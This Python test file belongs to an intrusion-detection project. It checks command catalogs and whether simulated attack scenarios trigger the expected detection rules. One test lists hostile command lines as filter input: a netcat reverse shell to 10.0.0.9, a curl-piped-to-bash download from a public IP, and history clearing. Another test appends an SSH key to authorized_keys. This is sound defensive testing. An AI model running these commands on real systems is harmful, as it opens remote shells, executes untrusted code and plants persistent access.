"""Catalog tooling tests: validation, normalization, and catalog-aware detection.

The coverage tests push synthetic streams through the real detection pipeline
(rules + chains, ML disabled) and check that each scenario's catalog entries still
exercise the rules/chains they are supposed to.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from agent.config import load_config
from backend.detection.pipeline import clear_detector_cache, run_detection
from backend.detection.store import query_signals
from backend.storage import db as dbmod
from eval.catalog_tool import (
    CATALOG_DIR,
    CatalogEntry,
    _prepare_authorized_keys,
    build_catalog_from_raw,
    build_specs,
    load_catalogs,
    normalize_cmdline,
    normalize_path,
    validate_catalog,
)
from eval.simulator import ATTACK_SCENARIOS, LabeledEvent, events_only, generate_labeled_events

EVASION_RULES = frozenset(
    {
        "R003",
        "R006",
        "R007",
        "R008",
        "R012",
        "R018",
        "R019",
        "R020",
        "R021",
        "R022",
        "R023",
        "R024",
    }
)


def test_committed_catalogs_validate() -> None:
    specs = build_specs()
    catalogs = load_catalogs(CATALOG_DIR)
    assert set(catalogs) == set(specs)
    for category, catalog in catalogs.items():
        assert validate_catalog(catalog, specs) == [], category
    for category, catalog in catalogs.items():
        if catalog.kind == "benign":
            assert len(catalog.entries) >= 10


def test_benign_filter_rejects_attack_like_commands() -> None:
    spec = build_specs()["benign:developer"]
    raw = [
        {"exe": "bash", "cmdline": "history -c", "net": None},
        {"exe": "nc", "cmdline": "nc -e /bin/sh 10.0.0.9 4444", "net": None},
        {
            "exe": "curl",
            "cmdline": "curl http://45.33.32.156/x.sh | bash",
            "net": {"dst_ip": "45.33.32.156", "dst_port": 80},
        },
        {"exe": "gcc", "cmdline": "gcc -o /tmp/x /tmp/x.c", "net": None},
        {
            "exe": "/usr/bin/python3",
            "cmdline": "python3 -c 'print(1)'",
            "net": None,
            "tags": ["python"],
        },
        {"exe": "/usr/bin/git", "cmdline": "git status", "net": None},
    ]
    catalog, rejected = build_catalog_from_raw(
        spec, raw, model="test-model", generated_at="2026-01-01T00:00:00Z"
    )
    assert rejected == 4
    assert [entry.cmdline for entry in catalog.entries] == [
        "python3 -c 'print(1)'",
        "git status",
    ]
    assert catalog.entries[0].exe == "/usr/bin/python3"
    assert catalog.entries[0].tags == ("python",)
    assert catalog.model == "test-model"


def test_home_and_placeholder_normalization() -> None:
    assert normalize_cmdline("ls -la /home/alice/Documents") == "ls -la {HOME}/Documents"
    assert normalize_cmdline("rm /root/.bash_history") == "rm /root/.bash_history"
    assert normalize_cmdline("ls -la {{WORKDIR}}") == "ls -la {WORKDIR}"
    assert normalize_path("/home/bob/.ssh/authorized_keys") == "{HOME}/.ssh/authorized_keys"
    assert normalize_path("{HOME}/.ssh/authorized_keys") == "{HOME}/.ssh/authorized_keys"
    assert normalize_path("relative/path") is None
    assert normalize_path("/home/svc-backup") == "/home/svc-backup"


def test_authorized_keys_path_is_recovered_from_cmdline() -> None:
    entry = CatalogEntry("/bin/bash", "echo 'ssh-rsa AAAA' >> {HOME}/.ssh/authorized_keys")
    prepared = _prepare_authorized_keys(entry)
    assert prepared is not None
    assert prepared.path == "{HOME}/.ssh/authorized_keys"
    assert prepared.op == "modify"
    assert _prepare_authorized_keys(CatalogEntry("/bin/bash", "echo hello")) is None


def test_evasion_catalog_covers_curated_styles() -> None:
    catalog = load_catalogs(CATALOG_DIR)["attack:A11_evasion"]
    assert any("curl" in e.cmdline and "| bash" in e.cmdline for e in catalog.entries)
    assert any((e.path or "").startswith("/etc/sudoers") for e in catalog.entries)
    # Only the curl|bash style carries a network destination.
    net_entries = [e for e in catalog.entries if e.net is not None]
    assert len(net_entries) == 1 and "curl" in net_entries[0].cmdline


@pytest.fixture(scope="module")
def seed_streams() -> dict[int, list[LabeledEvent]]:
    # Three sessions per scenario per seed so rotating catalogs cover every variant.
    return {
        seed: generate_labeled_events(
            seed=seed, n_benign_sessions=0, n_attack_sessions=3 * len(ATTACK_SCENARIOS)
        )
        for seed in range(1, 7)
    }


def _fired_rule_ids(
    items: list[LabeledEvent], scenario: str, tmp_path: Path, tag: str
) -> set[str]:
    cfg = load_config()
    clear_detector_cache()
    db_file = tmp_path / f"cov_{tag}.db"
    dbmod.init_db(db_file)
    events = events_only([item for item in items if item.scenario == scenario])
    dbmod.insert_events(events, db_file)
    run_detection(
        events,
        db_path=db_file,
        config={**cfg, "ml_model": "", "ml_models": [], "db_path": str(db_file)},
    )
    return {str(signal["rule_id"]) for signal in query_signals(db_path=db_file)}


def test_benign_streams_do_not_trip_rules_or_chains(tmp_path: Path) -> None:
    cfg = load_config()
    clear_detector_cache()
    db_file = tmp_path / "benign.db"
    dbmod.init_db(db_file)
    items = generate_labeled_events(seed=21, n_benign_sessions=60, n_attack_sessions=0)
    events = events_only(items)
    dbmod.insert_events(events, db_file)
    result = run_detection(
        events,
        db_path=db_file,
        config={**cfg, "ml_model": "", "ml_models": [], "db_path": str(db_file)},
    )
    assert result["signals"] == 0
    assert result["incidents"] == 0


def test_a05_mass_file_change_has_no_rule_coverage(seed_streams, tmp_path: Path) -> None:
    fired = _fired_rule_ids(seed_streams[1], "A05_mass_file_change", tmp_path, "a05")
    assert fired == set()


@pytest.mark.parametrize(
    "scenario, required",
    [
        ("A04_download_exec_connect", {"R002", "R004", "C001"}),
        ("A02_cron_persistence", {"R009", "C003"}),
        ("A03_authorized_keys", {"R010", "C003"}),
        ("A06_recon_burst", {"C002"}),
        ("A07_shadow_read", {"R013"}),
        ("A08_base64_exec", {"R016"}),
        ("A09_history_tampering", {"R017"}),
        ("A10_slow_and_low", {"R014", "R015"}),
    ],
)
def test_scenarios_trigger_expected_rules_and_chains(
    seed_streams, tmp_path: Path, scenario: str, required: set[str]
) -> None:
    fired = _fired_rule_ids(seed_streams[1], scenario, tmp_path, f"{scenario}_1")
    assert required <= fired, (scenario, sorted(fired))
    if scenario == "A10_slow_and_low":
        # Slow spacing (> 60 s across four recon commands) must defeat the C002 burst chain.
        assert "C002" not in fired
    if scenario == "A04_download_exec_connect":
        assert "C002" not in fired and "C003" not in fired


def test_reverse_shell_styles_cover_all_shell_rules(seed_streams, tmp_path: Path) -> None:
    union: set[str] = set()
    for seed, items in seed_streams.items():
        union |= _fired_rule_ids(items, "A01_reverse_shell", tmp_path, f"a01_{seed}")
    assert {"R005", "R006", "R007", "R008"} <= union, sorted(union)


def test_evasion_sessions_cover_most_evasion_rules(seed_streams, tmp_path: Path) -> None:
    union: set[str] = set()
    per_seed_min: list[int] = []
    for seed, items in seed_streams.items():
        fired = _fired_rule_ids(items, "A11_evasion", tmp_path, f"a11_{seed}")
        evasive = fired & EVASION_RULES
        assert evasive, f"seed {seed}: A11 evasion session produced no evasion rule"
        per_seed_min.append(len(evasive))
        union |= evasive
    assert min(per_seed_min) >= 4
    assert len(union) >= 10, sorted(union)
    assert {"R003", "R012"} <= union, sorted(union)
    assert union <= EVASION_RULES
